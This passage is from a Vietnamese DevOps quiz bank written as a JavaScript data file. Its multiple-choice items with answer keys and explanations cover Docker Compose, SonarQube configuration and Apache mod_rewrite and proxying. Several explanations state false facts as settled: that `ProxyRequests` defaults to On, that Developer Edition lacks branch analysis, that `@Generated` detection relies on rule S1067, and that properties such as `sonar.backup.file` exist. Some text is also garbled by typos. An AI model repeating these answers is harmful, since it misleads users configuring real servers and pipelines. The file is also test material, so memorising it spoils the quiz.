        'Định nghĩa và điều phối nhiều container (service, network, volume) chạy cùng nhau cho môi trường dev/ứng dụng nhiều thành phần',
        'Build tối ưu Dockerfile',
        'Push image lên private registry',
        'Quản lý cluster Kubernetes'
      ],
      answer: 0,
      explain: '```yaml\nservices:\n  api:\n    build: ./api\n    environment:\n      DB_HOST: db\n    depends_on:\n      db:\n        condition: service_healthy\n    ports: ["8080:8080"]\n    deploy:\n      resources:\n        limits: { cpus: \'1.5\', memory: 512M }\n\n  db:\n    image: postgres:16-alpine\n    environment:\n      POSTGRES_PASSWORD_FILE: /run/secrets/db_pass\n    secrets: [db_pass]\n    volumes: ["pgdata:/var/lib/postgresql/data"]\n    healthcheck:\n      test: [\'CMD-SHELL\', \'pg_isready -U postgres\']\n      interval: 10s\n      retries: 5\n\nvolumes:\n  pgdata:\nnetworks:\n  default:\n    driver: bridge\n```\n\nLệnh hay dùng:\n\n```bash\ndocker compose up -d --build\ndocker compose ps\ndocker compose logs -f api\ndocker compose exec api sh\ndocker compose down -v     # xoa ca volume\n```\n\n`depends_on` với `condition: service_healthy` là cách bảo đảm thứ tự khởi động đúng. Trong production Kubernetes thường thay thế Compose.',
      refs: ['https://docs.docker.com/compose/']
    },
    {
      id: 'docker-14', topic: 'docker', level: 'expert',
      question: 'Ở production, vì sao nên cấu hình **healthcheck** cho container?',
      options: [
        'Để orchestrator biết container còn sống: Docker Swarm/Kubernetes dùng nó để restart container lỗi, chỉ route traffic khi container ready, và hỗ trợ rolling update an toàn',
        'Để giảm dung lượng disk',
        'Để tăng tốc độ build image',
        'Để tự động scale container'
      ],
      answer: 0,
      explain: '```dockerfile\nHEALTHCHECK --interval=30s --timeout=3s --start-period=20s --retries=3 \\\n  CMD curl -fsS http://localhost:8080/health || exit 1\n```\n\nTác dụng:\n\n- **Kubernetes**: probe `readiness`/`liveness` thường dùng cùng endpoint -> `kubectl` biết pod sẵn sàng nhận traffic chưa\n- **Docker Swarm**: task được restart nếu health fail, và service chỉ đưa traffic tới task `healthy`\n- **Rolling update**: task mới phải healthy trước khi task cũ bị dừng -> tránh downtime\n\nLưu ý: `start-period` rất quan trọng — app cần thời gian khởi động, nếu không sẽ bị restart liên tục. Healthcheck phải **nhẹ** và **không phụ thuộc** vào service khác (tránh cascading failure).',
      refs: ['https://docs.docker.com/reference/dockerfile/#healthcheck']
    },

    /* ======================= SONARQUBE ======================= */
    {
      id: 'sonar-01', topic: 'sonar', level: 'basic',
      question: 'SonarQube dùng để làm gì?',
      options: [
        'Quản lý chất lượng code: phân tích tĩnh (static analysis), phát hiện code smell, lỗi, lỗ hổng bảo mật và theo dõi "technical debt"',
        'Chạy unit test tự động',
        'Quản lý dependency của dự án',
        'Deploy ứng dụng lên Kubernetes'
      ],
      answer: 0,
      explain: 'SonarQube là **Continuous Inspection**: thu thập và phân tích mã nguồn để đo chất lượng theo "definition of done".\n\nCác tính năng chính:\n\n- Phân tích tĩnh theo nhiều rule set (Java, JS/TS, Python, C#, Go, SQL...)\n- Phát hiện bug, vulnerability, code smell\n- Báo cáo **Duplicated Lines**, **Technical Debt**, **Coverage** (qua plugin test coverage)\n- **Quality Gate**: chặn merge khi chất lượng dưới ngưỡng\n- Dashboard theo dự án, branch, pull request\n\nNó không thay thế unit test hay code review — nó bổ sung bằng phân tích tự động và nhất quán.',
      refs: ['https://docs.sonarsource.com/sonarqube-server/']
    },
    {
      id: 'sonar-02', topic: 'sonar', level: 'basic',
      question: 'Ý nghĩa của các chỉ số: **Code Smells**, **Bugs**, **Vulnerabilities**?',
      options: [
        'Code Smells = vấn đề thiết kế/cấu trúc (maintainability); Bugs = lỗi logic có thể gây sai hành vi; Vulnerabilities = lỗ hổng bảo mật',
        'Cả ba là cùng một loại lỗi',
        'Bugs = lỗi cú pháp compile, Code Smells = lỗi runtime',
        'Vulnerabilities = số lượng dependency cũ'
      ],
      answer: 0,
      explain: '| Khái niệm | Ý nghĩa | Mức độ |\n|---|---|---|\n| **Bugs** | Lỗi logic, có thể gây kết quả sai / crash | Blocker, Critical, Major |\n| **Vulnerabilities** | Lỗ hổng bảo mật (SQL injection, XSS, hardcoded secret...) | Blocker, Critical, Major, Minor |\n| **Code Smells** | Vấn đề về khả năng bảo trì: code trùng lặp, method quá dài, biến đặt tên tệ, cyclomatic complexity cao | Minor, Major, Critical |\n\nSonar phân loại theo **severity** (mức nghiêm trọng) và **rule** (quy tắc cụ thể). Tổng "issues" = bugs + vulnerabilities + code smells.',
      refs: ['https://docs.sonarsource.com/sonarqube-server/user-guide/issues/']
    },
    {
      id: 'sonar-03', topic: 'sonar', level: 'advanced',
      question: '**Quality Gate** trong SonarQube hoạt động thế nào?',
      options: [
        'Tập hợp điều kiện (ví dụ: không có Blocker/Critical issue mới, coverage >= 80%, duplication <= 3%) — pipeline fail nếu điều kiện không đạt',
        'Một loại plugin kiểm tra license',
        'Cơ chế duyệt PR bắt buộc',
        'Bộ lọc issue theo ngôn ngữ'
      ],
      answer: 0,
      explain: 'Quality Gate là cổng chất lượng cho từng project. Ví dụ cấu hình:\n\n```\nCondition: New Code\n- New issues (Blocker) = 0\n- New issues (Critical) = 0\n- Coverage on New Code >= 80%\n- Duplicated Lines on New Code <= 3%\n```\n\nLuật **New Code** là khuyến nghị chuẩn: đo trên code mới kể từ branch đầu tiên -> đội dần cải thiện thay vì bị chặn bởi nợ kỹ thuật cũ.\n\nTích hợp CI:\n\n```bash\nsonar-scanner \\\n  -Dsonar.projectKey=orders-service \\\n  -Dsonar.host.url=$SONAR_HOST_URL \\\n  -Dsonar.token=$SONAR_TOKEN \\\n  -Dsonar.branch.name=$GIT_BRANCH \\\n  -Dsonar.qualitygate.wait=true \\\n  -Dsonar.qualitygate.timeout=300\n```\n\n`sonar.qualitygate.wait=true` khiến scanner **exit code khác 0** nếu gate fail -> pipeline tự fail -> PR bị chặn.',
      refs: ['https://docs.sonarsource.com/sonarqube-server/user-guide/quality-gates/']
    },
    {
      id: 'sonar-04', topic: 'sonar', level: 'advanced',
      question: 'Làm sao để SonarQube phân biệt **code mới** (new code) trong Pull Request?',
      options: [
        'Cần branch đã được phân tích trước đó (lần chạy đầu tạo "reference branch"), Sonar so sánh với reference branch để tính new code',
        'Sonar luôn coi toàn bộ file trong PR là code mới',
        'Dùng file `sonar-project.properties` chỉ định thủ công từng dòng',
        'Sonar dùng git blame để tự suy ra'
      ],
      answer: 0,
      explain: 'Cơ chế **reference branch**: Sonar lưu snapshot (measures) của branch chính từ lần phân tích gần nhất. Khi phân tích PR branch, nó đánh dấu code là "new" nếu **dòng đó không tồn tại trong reference branch**.\n\nYêu cầu:\n\n- Branch chính (vd `main`) **phải được phân tích** ít nhất một lần\n- PR branch phải kế thừa được lịch sử git từ branch chính (merge/rebase)\n- Cần lưu đủ lịch sử phân tích trên DB (kể từ Sonar 8.x, DB không còn lưu đo lường lịch sử nữa)\n\nCấu hình trong project:\n```yaml\nsonar.projectKey: orders\nsonar.newCode.referenceBranch: main\n```\n\nNếu không thiết lập, Sonar dùng mốc thời gian hoặc phiên bản gần nhất.',
      refs: ['https://docs.sonarsource.com/sonarqube-server/user-guide/branches/']
    },
    {
      id: 'sonar-05', topic: 'sonar', level: 'advanced',
      question: 'Cách nạp **test coverage** (JaCoCo / Cobertura) vào SonarQube?',
      options: [
        'Sinh report coverage trong bước test rồi truyền đường dẫn bằng `sonar.coverage.jacoco.xmlReportPaths` (tương tự `sonar.coverageReportPaths` cho generic)',
        'Sonar tự chạy test và đo coverage',
        'Copy file coverage vào thư mục source',
        'Chỉ cần chạy `sonar-scanner` là đủ'
      ],
      answer: 0,
      explain: '```bash\n# Maven\nmvn -B test jacoco:report\n\n# Truyen report path cho Sonar\nsonar-scanner \\\n  -Dsonar.coverage.jacoco.xmlReportPaths=target/site/jacoco/jacoco.xml \\\n  -Dsonar.sources=src/main/java \\\n  -Dsonar.tests=src/test/java \\\n  -Dsonar.test.inclusions=**/*Test.java\n```\n\nVới JS/TS cần plugin `sonar-javascript` và file `coverage/lcov.info`:\n\n```bash\n-Dsonar.javascript.lcov.reportPaths=coverage/lcov.info\n```\n\nLưu ý:\n\n- Phải chỉ rõ đúng `sonar.sources`/`sonar.tests`\n- Với project đa module, dùng `sonar.coverage.jacoco.xmlReportPaths` chứa nhiều path phân tách bằng dấu phẩy\n- Nếu không có coverage, Sonar hiển thị 0% -> nên dùng gate trên **new code** để đội dần cải thiện',
      refs: ['https://docs.sonarsource.com/sonarqube-server/analyzing-source-code/test-coverage/']
    },
    {
      id: 'sonar-06', topic: 'sonar', level: 'expert',
      question: 'Vì sao nên chạy SonarQube **trên server riêng** thay vì chạy inline trong pipeline?',
      options: [
        'Server Sonar giữ cơ sở dữ liệu lịch sử phân tích, có web server riêng; chạy inline làm pipeline chậm, nhiều job tranh chấp tài nguyên và dễ mất dữ liệu khi job bị hủy',
        'Sonar bắt buộc phải chạy trên máy riêng vì lý do bảo mật của license',
        'Để Sonar không gửi email',
        'Vì Jenkins không hỗ trợ chạy scanner song song'
      ],
      answer: 0,
      explain: 'Lý do vận hành:\n\n- **Tốc độ**: SonarQube Server khởi động Web server + Elasticsearch + DB, không nên khởi động lại mỗi job\n- **Tài nguyên**: scanner cần RAM ~2GB, nhiều job song song sẽ tranh chấp CPU/RAM agent\n- **Dữ liệu**: server giữ lịch sử đo lường và snapshot để tính new code — job inline mất dữ liệu khi bị hủi\n- **Tách biệt**: Sonar là hạ tầng dùng chung, cần HA và backup riêng\n\nHai mô hình:\n\n1. **SonarQube Server** — đầy đủ tính năng, lưu lịch sử, dành cho tổ chức\n2. **SonarQube Community / Developer Edition** — bản mở, không có branch/PR analysis (chỉ `main` branch), phù hợp để dùng thử\n\nMô hình **SonarQube Cloud (SaaS)** là lựa chọn thay thế dạng managed.',
      refs: ['https://docs.sonarsource.com/sonarqube-server/']
    },
    {
      id: 'sonar-07', topic: 'sonar', level: 'expert',
      question: 'Tại sao SonarQube cần **Elasticsearch** và các yêu cầu về RAM của nó?',
      options: [
        'Sonar lưu trữ và index kết quả phân tích trong Elasticsearch; cần cấu hình `sonar.search.javaOpts=-Xms2g -Xmx2g` và `sonar.web.javaOpts=-Xms512m -Xmx512m`, đồng thời tắt mmap nếu ES chạy cùng host',
        'Elasticsearch chỉ dùng cho hiển thị dashboard',
        'Để Sonar có thể gửi notification email',
        'Không liên quan — Elasticsearch là tuỳ chọn'
      ],
      answer: 0,
      explain: '```properties\n# sonar.properties\nsonar.search.javaOpts=-Xms2g -Xmx2g\nsonar.web.javaOpts=-Xms512m -Xmx512m\nsonar.search.host=127.0.0.1\nsonar.search.port=9001\n```\n\nLưu ý vận hành:\n\n- Từ SonarQube 9.x/10.x dùng **OpenSearch** cho bản Enterprise, Elasticsearch cho bản cộng mở\n- **Bootstrap check**: SonarQube từ chối start nếu Elasticsearch không đạt yêu cầu heap (thường 1/2 RAM, max 2GB) và `bootstrap.memory_lock`\n- Khi ES chạy cùng host: `sonar.search.javaAdditionalOpts=-Dnode.store.allow_mmap=false`\n- **Không** expose ES port ra ngoài\n- Backup: dùng `sonar.backup.file` hoặc `sonar.backup.mssql`/`postgres`\n\nRAM khuyến nghị tối thiểu: 4GB cho server nhỏ, 8GB+ khi nhiều project.',
      refs: ['https://docs.sonarsource.com/sonarqube-server/instance-administration/']
    },
    {
      id: 'sonar-08', topic: 'sonar', level: 'expert',
      question: 'Phân biệt **SonarQube Server**, **SonarQube Cloud (SaaS)** và **SonarQube Community Build**?',
      options: [
        'Server: tự host, đầy đủ tính năng (branch, PR, portfolio); Cloud: SaaS của SonarSource, không cần vận hành; Community Build: bản mở, chỉ phân tích nhánh chính',
        'Cả ba giống nhau hoàn toàn',
        'Cloud là bản offline của Server',
        'Community Build là bản thương mại đầy đủ'
      ],
      answer: 0,
      explain: '| Đặc điểm | Server | Cloud (SaaS) | Community Build |\n|---|---|---|---|\n| Vận hành | Tự host (VM, K8s) | SonarSource quản lý | Tự host |\n| Branch & PR analysis | Có | Có | **Không** (chỉ main branch) |\n| Dữ liệu | Trong hạ tầng của bạn | Cloud của SonarSource | Trong hạ tầng của bạn |\n| Phí | License + hạ tầng | Theo người dùng / tháng | Miễn phí |\n| Phù hợp | Yêu cầu data residency, tuỳ biến sâu | Đội nhỏ muốn nhanh, ít vận hành | Học, đánh giá, project nhỏ |\n\nCả ba đều dùng chung bộ rule engine và cùng plugin ecosystem (Scanner, Maven/Gradle, IDE plugin).',
      refs: ['https://www.sonarsource.com/products/sonarqube/']
    },
    {
      id: 'sonar-09', topic: 'sonar', level: 'basic',
      question: 'File `sonar-project.properties` dùng để làm gì?',
      options: [
        'Cấu hình thuộc tính phân tích cho SonarScanner tại thư mục gốc project (project key, sources, exclusions, coverage paths...)',
        'Cấu hình database kết nối tới SonarQube',
        'Khai báo dependency của Maven',
        'Định nghĩa rule tùy chỉnh'
      ],
      answer: 0,
      explain: '```properties\nsonar.projectKey=orders-service\nsonar.projectName=Orders Service\nsonar.projectVersion=1.4.0\nsonar.sourceEncoding=UTF-8\n\nsonar.sources=src/main/java\nsonar.tests=src/test/java\nsonar.exclusions=**/generated/**,**/dto/**,**/*Config.java\nsonar.coverage.exclusions=**/config/**\nsonar.coverage.jacoco.xmlReportPaths=target/site/jacoco/jacoco.xml\nsonar.java.binaries=target/classes\nsonar.sourceEncoding=UTF-8\n```\n\nƯu tiên thứ tự: **scanner properties (CLI) > `sonar-project.properties` > mặc định**.\n\nMẹo: dùng `sonar.exclusions` để loại code sinh tự động (protobuf, DTO, entity) tránh báo động giả; dùng `sonar.cpd.exclusions` để bỏ qua duplicate sinh máy.',
      refs: ['https://docs.sonarsource.com/sonarqube-server/analyzing-source-code/scanners/scanner-environment/']
    },
    {
      id: 'sonar-10', topic: 'sonar', level: 'advanced',
      question: 'Plugin `sonar-*` trong Maven/Gradle khác gì so với `sonar-scanner` CLI?',
      options: [
        'Plugin tự động thu thập classpath, binary và report coverage từ build tool, ít cấu hình hơn; CLI là lựa chọn đa nền tảng cho ngôn ngữ không có plugin chính thức',
        'Plugin scan toàn bộ monorepo còn CLI chỉ scan 1 module',
        'CLI mới hơn nên luôn tốt hơn',
        'Plugin không cần SonarQube server'
      ],
      answer: 0,
      explain: '```xml\n<!-- pom.xml -->\n<plugin>\n  <groupId>org.sonarsource.scanner.maven</groupId>\n  <artifactId>sonar-maven-plugin</artifactId>\n  <version>5.0.0</version>\n</plugin>\n```\n\n```bash\nmvn clean verify sonar:sonar\n```\n\n```groovy\n// build.gradle\nplugins { id \'org.sonarqube\' version \'5.0\' }\nsonarqube { properties { property \'sonar.projectKey\', \'orders\' } }\n```\n\n| | Plugin build tool | sonar-scanner CLI |\n|---|---|---|\n| Phát hiện | Maven, Gradle, .NET, MSBuild | Đa nền tảng (mọi ngôn ngữ) |\n| Binary/classpath | Tự động | Thủ công (`sonar.java.binaries`) |\n| Coverage | Tự sinh (JaCoCo) | Phải chỉ định path |\n\nCả hai đều cần `SONAR_TOKEN` và `SONAR_HOST_URL`.\n\nLưu ý version plugin phải tương thích với SonarQube server; plugin 5.x cần server 9.9+.',
      refs: ['https://docs.sonarsource.com/sonarqube-server/analyzing-source-code/scanners/scanner-for-maven/']
    },
    {
      id: 'sonar-12', topic: 'sonar', level: 'advanced',
      question: 'Sonar báo "**NullPointerException** possible" — đây là loại issue gì và xử lý thế nào?',
      options: [
        'Loại **Bug** (logic) với mức độ Major/Blocker; đây là phát hiện tĩnh dựa trên data-flow, cần review và sửa code hoặc thêm guard/Optional/annotation @Nullable',
        'Code Smell, chỉ mang tính gợi ý thẩm mỹ',
        'Vulnerability bảo mật',
        'Lỗi cấu hình project'
      ],
      answer: 0,
      explain: 'Sonar dùng **taint/flow analysis** để suy ra một biến có thể null tại điểm dereference. Đây là **Bug** class (nghiêm trọng về đúng đắn logic).\n\nCách xử lý:\n\n```java\n// 1. Guard ro rang\nif (user == null) { throw new NotFoundException(\'user not found\'); }\n\n// 2. Optional + map/ifPresent\nOptional.ofNullable(user)\n       .map(User::getEmail)\n       .ifPresent(this::send);\n\n// 3. Bat buoc contract bang annotation\n@NonNull private final User user;   // Lombok / jetbrains / spotbugs\n```\n\nNếu đây là **false positive**, có thể đánh dấu &quot;Won’t Fix&quot; với lý do — Sonh tất cả rule đều có thể bị override, nhưng cần discipline để không lạm dụng.\n\nĐây cũng là lý do **Code Review + Sonar** bổ trợ nhau: Sonar bắt pattern, người review đánh giá ngữ cảnh.',
      refs: ['https://rules.sonarsource.com/java/RSPEC-']
    },
    {
      id: 'sonar-13', topic: 'sonar', level: 'expert',
      question: 'Tại sao không nên để chỉ số Sonar "trượt" trong CI mà không ai hành động?',
      options: [
        'Tạo cảm giác an toàn giả (false confidence), đội dần quen bỏ qua cảnh báo thật, và technical debt tích luỹ vô hạn — nên có lộ trình cải thiện có thời hạn và owner rõ ràng',
        'Vì Sonar chỉ hoạt động trên Java',
        'Vì chỉ số Sonar không liên quan tới bảo mật',
        'Vì CI sẽ bị chậm'
      ],
      answer: 0,
      explain: '**Anti-pattern**: đặt gate "chỉ cảnh báo, không chặn" rồi bỏ qua.\n\nHậu quả: đội mất đi cảm giác "cảnh báo có ý nghĩa", Sonar trở thành nhiễu, lỗi thật bị bỏ lọt.\n\nCách làm đúng:\n\n1. **Gate trên new code** ngay từ đầu — không chặn vì nợ cũ\n2. **Lộ trình từng bước**: Blocker/Critical = fail ngay; Major = cảnh báo rồi fail sau 1–2 tháng; Code smell = backlog kỹ thuật\n3. **Baseline**: chụp lại mức hiện tại để đo lại tiến bộ\n4. **Owner + SLA**: mỗi issue có người chịu trách nhiệm, review định kỳ\n5. **SLO cho code quality** trong dashboard trưởng nhóm\n\nQuan trọng: Sonar là **công cụ hỗ trợ quyết định**, không phải mục tiêu. Mục tiêu là giảm defect và tăng tốc giao hàng.',
      refs: ['https://docs.sonarsource.com/sonarqube-server/user-guide/']
    },
    {
      id: 'sonar-14', topic: 'sonar', level: 'advanced',
      question: 'Cấu hình `sonar.exclusions` khác `sonar.coverage.exclusions` như thế nào?',
      options: [
        '`sonar.exclusions` loại code khỏi **mọi** phân tích (issue + coverage); `sonar.coverage.exclusions` chỉ loại khỏi tính coverage nhưng vẫn phân tích issue',
        'Hai cái giống nhau',
        '`sonar.exclusions` chỉ áp dụng cho test code',
        '`sonar.coverage.exclusions` dùng cho frontend'
      ],
      answer: 0,
      explain: '```properties\n# Loai khoi TOAN BO phan tich (khong issue, khong coverage, khong duplications)\nsonar.exclusions=**/generated/**,**/*Dto.java,**/entity/**,**/node_modules/**\n\n# Chi loai khoi COVERAGE (van bao loi code smell)\nsonar.coverage.exclusions=**/config/**,**/dto/**,**/Application.java\n\n# Loai khoi CPD (duplicate) rieng\nsonar.cpd.exclusions=**/generated/**\n\n# Loai khoi TEST phan tich\nsonar.test.exclusions=**/ITest.java,**/*IntegrationTest.java\n```\n\nNguyên tắc: **loại trừ có chủ đích, có tài liệu**. Loại quá nhiều => mất khả năng phát hiện lỗi; loại thiếu => nhiễu cảnh báo giả.\n\nMẹo: đánh dấu code sinh tự động bằng annotation `@Generated` (Java) để Sonar tự nhận diện qua rule S1067.',
      refs: ['https://docs.sonarsource.com/sonarqube-server/analyzing-source-code/scanners/scanner-environment/']
    },

    /* ======================= APACHE MOD_REWRITE ======================= */
    {
      id: 'mod_rewrite-01', topic: 'mod_rewrite', level: 'basic',
      question: 'Module `mod_rewrite` của Apache dùng để làm gì?',
      options: [
        'Viết lại URL (URL rewriting) theo quy tắc: chuyển hướng, rewrite path, đổi tên file, reverse proxy nội bộ',
        'Mã hoá kết nối TLS',
        'Cân bằng tải round-robin',
        'Ghi log truy cập'
      ],
      answer: 0,
      explain: '`mod_rewrite` cho phép thay đổi URL *trước khi* Apache xử lý request, theo quy tắc (regular expression) trong file `.htaccess` hoặc `VirtualHost`.\n\n```apache\nRewriteEngine On\nRewriteRule ^/old/(.*)$ /new/$1 [R=301,L]\n```\n\nCác use case phổ biến:\n\n- **Canonical URL**: chuyển `example.com` -> `www.example.com` hoặc http -> https\n- **Ẩn đuôi file**: `/products` -> `/products.php`\n- **Force HTTPS**\n- **Reverse proxy**: dùng `ProxyPass`/`ProxyPassReverse` (bắt buộc cho `mod_proxy`)\n- **Loại bỏ `/index.html` khỏi URL**\n\nCần `AllowOverride` đúng và module đã được load (`a2enmod rewrite`).',
      refs: ['https://httpd.apache.org/docs/current/mod/mod_rewrite.html']
    },
    {
      id: 'mod_rewrite-02', topic: 'mod_rewrite', level: 'basic',
      question: 'Cờ `[L]` (LAST) trong `RewriteRule` có ý nghĩa gì?',
      options: [
        'Dừng xử lý các rule rewrite còn lại trong vòng hiện tại và chuyển sang vòng lặp mới (với [R] thì trả redirect)',
        'Log lại URL đã rewrite',
        'Giới hạn số lần loop tối đa là 10',
        'Cho phép rule áp dụng cho thư mục con'
      ],
      answer: 0,
      explain: '**Các cờ thường dùng:**\n\n| Cờ | Ý nghĩa |\n|---|---|\n| `[L]` | LAST — dừng xử lý rule hiện tại, quay lại vòng đầu với URL đã sửa |\n| `[R]` | Redirect — trả response 3xx (kèm `=301`/`=302`) |\n| `[F]` | Forbidden — trả 403 |\n| `[G]` | Gone — trả 410 |\n| `[NC]` | No Case — không phân biệt hoa thường |\n| `[QSA]` | Query String Append — giữ query string cũ rồi thêm mới |\n| `[S]` | Skip — bỏ qua N rule |\n| `[PT]` | Pass — chuyển xử lý cho handler (không dùng trong .htaccess) |\n| `[E=VAR:VAL]` | Set biến môi trường |\n\n**Quan trọng:** `RewriteRule` trong `.htaccess` chạy *sau* khi URL đã rút gọn thành đường dẫn tương đối trong thư mục, nên thường dùng `^` thay vì `^/` cho khớp đúng.',
      refs: ['https://httpd.apache.org/docs/current/mod/mod_rewrite.html#flags']
    },
    {
      id: 'mod_rewrite-03', topic: 'mod_rewrite', level: 'advanced',
      question: 'Khác biệt giữa `RewriteRule` và `RewriteCond`?',
      options: [
        '`RewriteCond` đặt điều kiện cho rule kế tiếp (test biến, so khớp chuỗi); `RewriteRule` là hành động thực thi khi điều kiện thoả mãn',
        '`RewriteCond` định nghĩa URL đích, `RewriteRule` là nguồn',
        '`RewriteCond` chỉ dùng trong VirtualHost',
        'Không có khác biệt, chúng là tương đương'
      ],
      answer: 0,
      explain: '`RewriteCond` đặt điều kiện, `RewriteRule` là hành động. Rule chỉ chạy khi **tất cả** condition trước nó (liên tiếp) thoả mãn.\n\n```apache\n# Chi chuyen HTTPS, khong redirect neu file ton tai\nRewriteCond %{HTTPS} !=on\nRewriteCond %{REQUEST_FILENAME} !-f\nRewriteRule ^(.*)$ https://%{HTTP_HOST}/$1 [R=301,L]\n```\n\n**Điều kiện thường dùng:**\n\n```apache\nRewriteCond %{HTTP_HOST} ^example\\.com$          [NC]\nRewriteCond %{REQUEST_URI} !^/api/                 # loai trừ API\nRewriteCond %{HTTP:X-Forwarded-Proto} !https\n```\n\nBiến điều kiện phổ biến: `%{HTTP_HOST}`, `%{REQUEST_URI}`, `%{REQUEST_FILENAME}`, `%{QUERY_STRING}`, `%{HTTPS}`, `%{HTTP:X-Forwarded-For}`, `%{REQUEST_METHOD}`.\n\nMẹo: `RewriteCond` với `!` phủ định, `=` so khớp chính xác, `-f`/`-d` kiểm tra file/thư mục, `-s` file không rỗng.',
      refs: ['https://httpd.apache.org/docs/current/mod/mod_rewrite.html']
    },
    {
      id: 'mod_rewrite-04', topic: 'mod_rewrite', level: 'advanced',
      question: 'Rewrite loop ("đã vượt quá 10 vòng lặp") xảy ra khi nào và cách tránh?',
      options: [
        'Khi URL sau khi rewrite lại khớp rule (vd redirect trong .htaccess và rewrite trong vhost cùng tác động); tránh bằng cờ [END] hoặc [N] giới hạn, và kiểm tra điều kiện để không rewrite lại chính nó',
        'Khi server quá tải',
        'Khi dùng `RewriteRule` với `mod_proxy`',
        'Khi thiếu `RewriteEngine On`'
      ],
      answer: 0,
      explain: 'Apache giới hạn **10 vòng lặp** rewrite cho mỗi request rồi trả 500. Nguyên nhân phổ biến: URL đã được rewrite thành dạng khác nhưng vẫn khớp rule.\n\nCách tránh:\n\n```apache\n# 1. Dung [END] de ket thuc xu ly rewrite ngay\nRewriteRule ^/old/(.*)$ /new/$1 [R=302,L,END]\n\n# 2. Dung bien NO_REWRITE\nRewriteRule ^/new/(.*)$ - [L]\nRewriteRule ^/old/(.*)$ /new/$1 [R=302,L]\n\n# 3. Kiem tra dieu kien khac biet\nRewriteCond %{THE_REQUEST} !/old/\nRewriteRule ^/old/(.*)$ /new/$1 [R=301,L]\n```\n\n`[END]` (Apache 2.4) dừng xử lý rewrite và chuyển sang request processing — khác `[L]` ở chỗ không bắt đầu vòng lặp mới. **Không** dùng `[END]` trong `.htaccess` (sẽ bị lỗi vì `.htaccess` không cho phép thoát context per-directory).',
      refs: ['https://httpd.apache.org/docs/current/mod/mod_rewrite.html#rewritecond']
    },
    {
      id: 'mod_rewrite-05', topic: 'mod_rewrite', level: 'advanced',
      question: 'Rewrite trong `.htaccess` khác rewrite trong `VirtualHost` như thế nào?',
      options: [
        'Trong `.htaccess`, rewrite áp dụng sau khi URL bị rút gọn thành đường dẫn tương đối và khớp `^` với đường dẫn sau thư mục; trong `VirtualHost` áp dụng trước khi URL rút gọn và `^` khớp toàn bộ đường dẫn',
        'Không có khác biệt',
        '`.htaccess` chỉ hỗ trợ rewrite không có điều kiện',
        '`.htaccess` nhanh hơn vì không cần restart'
      ],
      answer: 0,
      explain: '**Trong `VirtualHost`** (server config):\n```apache\nRewriteRule ^/old/(.*)$ /new/$1 [R=301,L]   # khop ca duong dan\n```\n\n**Trong `.htaccess`** (per-directory):\n```apache\nRewriteRule ^old/(.*)$ new/$1 [R=301,L]        # khop duong dan TUONG DOI (bo /thu-muc)\n```\n\nHệ quả thực tế: cùng một rule nhưng khác kết quả -> **copy-paste rule từ .htaccess sang vhost là nguồn bug phổ biến**.\n\nVề hiệu năng: `.htaccess` phải **đọc file từ đĩa ở mỗi request** và `AllowOverride` ràng buộc; cấu hình trong `VirtualHost` được cache trong RAM -> **nhanh hơn đáng kể**. Với traffic cao, luôn đặt rewrite trong vhost/server config.',
      refs: ['https://httpd.apache.org/docs/current/howto/access.html']
    },
    {
      id: 'mod_rewrite-06', topic: 'mod_rewrite', level: 'expert',
      question: 'Chuyển mọi HTTP traffic sang HTTPS bằng `mod_rewrite` nên viết thế nào cho đúng chuẩn?',
      options: [
        'Dùng `RewriteCond %{HTTPS} !=on` (hoặc kiểm tra `X-Forwarded-Proto` khi sau reverse proxy) kết hợp `RewriteRule ... [R=301,L]` và chỉ áp dụng cho GET/HEAD để tránh hỏng POST',
        'Dùng `RewriteRule ^ https://%{HTTP_HOST}%{REQUEST_URI} [R=301,L]` không cần điều kiện',
        'Chỉ cần bật `SSLEngine on`',
        'Dùng `Redirect 301` trong .htaccess'
      ],
      answer: 0,
      explain: '```apache\n# Case 1: Apache la TLS terminator\nRewriteEngine On\nRewriteCond %{REQUEST_METHOD} ^(GET|HEAD)$\nRewriteCond %{HTTPS} !=on\nRewriteRule ^ https://%{HTTP_HOST}%{REQUEST_URI} [R=301,L,END]\n\n# Case 2: Nam sau reverse proxy (X-Forwarded-Proto)\nRewriteCond %{HTTP:X-Forwarded-Proto} !https\nRewriteRule ^ https://%{HTTP_HOST}%{REQUEST_URI} [R=301,L,END]\n\n# Case 3: Modern Apache 2.4 - khong can mod_rewrite\n<VirtualHost *:80>\n  ServerName example.com\n  Redirect permanent / https://example.com/\n</VirtualHost>\n```\n\nLưu ý quan trọng:\n\n- **Luôn dùng 301 (permanent)** để browser cache, 302 sẽ không có tác dụng dài hạn\n- **Giới hạn GET/HEAD** nếu không chắc POST sẽ redirect đúng body (Apache 2.4.16+ hỗ trợ redirect POST nhưng cần test)\n- Nếu sau LB, phải chắc LB set header `X-Forwarded-Proto` đúng, nếu không sẽ tạo **redirect loop**\n- Cân nhắc `HSTS` (header `Strict-Transport-Security`) sau khi HTTPS ổn định',
      refs: ['https://httpd.apache.org/docs/current/2.4/mod/mod_rewrite.html']
    },
    {
      id: 'mod_rewrite-07', topic: 'mod_rewrite', level: 'expert',
      question: 'Khi Apache là **reverse proxy**, vì sao cần `ProxyPassReverse`?',
      options: [
        'Backend có thể trả về header `Location`/`Content-Location`/`URI` chứa URL nội bộ; `ProxyPassReverse` sửa lại để client không bị redirect tới địa chỉ nội bộ',
        'Để nén response',
        'Để cache response ở proxy',
        'Để tăng số kết nối đồng thời'
      ],
      answer: 0,
      explain: '```apache\nProxyPass        /api/ http://backend:8080/api/\nProxyPassReverse /api/ http://backend:8080/api/\n```\n\nVí dụ: backend trả `302 Location: http://backend:8080/login` -> client sẽ đi thẳng tới `backend` (không qua proxy, có thể không resolve được trong mạng nội bộ, mất cookie domain, bypass WAF).\n\n`ProxyPassReverse` sửa header thành `Location: https://public.example.com/login`.\n\nNgoài ra cần:\n\n```apache\nRequestHeader set X-Forwarded-Proto \"https\"\nRequestHeader set X-Forwarded-Port \"443\"\n```\n\n(Module `mod_headers` + `mod_setenvif`)\n\nCác lựa chọn khác: `ProxyPreserveHost On`, `ProxyRequests Off` (quan trọng: mặc định `ProxyRequests` là **On** khiến Apache hoạt động như forward proxy -> rủi ro open proxy).',
      refs: ['https://httpd.apache.org/docs/current/mod/mod_proxy.html']
    },
    {
      id: 'mod_rewrite-08', topic: 'mod_rewrite', level: 'expert',
      question: 'RewriteRule dùng **external redirect** `[R]` có điểm gì khác biệt so với internal rewrite không có `[R]`?',
      options: [
        '`[R]` gửi response 3xx cho client (URL thay đổi hiển thị trên thanh địa chỉ, thường mất POST body); internal rewrite chuyển tiếp xử lý nội bộ, client không thấy thay đổi',
        '`[R]` nhanh hơn',
        'Không có khác biệt',
